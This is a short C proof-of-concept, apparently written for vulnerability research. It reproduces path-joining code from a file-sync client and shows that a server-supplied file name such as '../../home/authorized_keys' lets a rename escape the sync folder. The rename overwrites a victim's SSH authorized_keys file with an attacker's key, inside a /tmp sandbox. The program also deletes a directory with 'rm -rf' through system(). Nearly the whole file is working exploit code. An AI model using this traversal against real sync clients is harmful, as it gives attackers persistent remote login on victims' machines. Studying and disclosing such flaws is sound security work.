#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>

// EXACT transcription of PathTuple::pathAppend (discovery.h:68) and fullLocalPath (owncloudpropagator.cpp:881)
static void pathAppend(char *out, const char *base, const char *name) {
  if (base[0] == 0) { strcpy(out, name); return; }
  sprintf(out, "%s/%s", base, name);
}

static void put(const char *p, const char *s) { int f=open(p,O_CREAT|O_WRONLY|O_TRUNC,0644); write(f,s,strlen(s)); close(f); }
static void show(const char *p) {
  char b[96]={0}; int f=open(p,O_RDONLY);
  if(f<0){ printf("  %-46s <absent>\n", p); return; }
  int n=read(f,b,sizeof(b)-1); close(f);
  if(n>0 && b[n-1]=='\n') b[n-1]=0;
  printf("  %-46s [%s]\n", p, b);
}

int main(void) {
  system("rm -rf /tmp/mk3 && mkdir -p /tmp/mk3/syncroot /tmp/mk3/home");
  put("/tmp/mk3/home/authorized_keys", "ssh-ed25519 AAAA...victims-real-key");
  put("/tmp/mk3/syncroot/evil", "ssh-ed25519 AAAA...ATTACKER-KEY");

  // the server lists a file whose NAME is the traversal string
  char target[512];
  pathAppend(target, "", "../../home/authorized_keys");      // _target for the renamed entry
  printf("server-supplied name -> _target = %s\n", target);

  char full[512];
  pathAppend(full, "/tmp/mk3/syncroot", target);              // fullLocalPath(_renameTarget)
  printf("fullLocalPath(_renameTarget) = %s\n\n", full);

  printf("BEFORE\n"); show("/tmp/mk3/home/authorized_keys");
  int r = rename("/tmp/mk3/syncroot/evil", full);
  printf("rename rc=%d\n\nAFTER\n", r);
  show("/tmp/mk3/home/authorized_keys");
  return 0;
}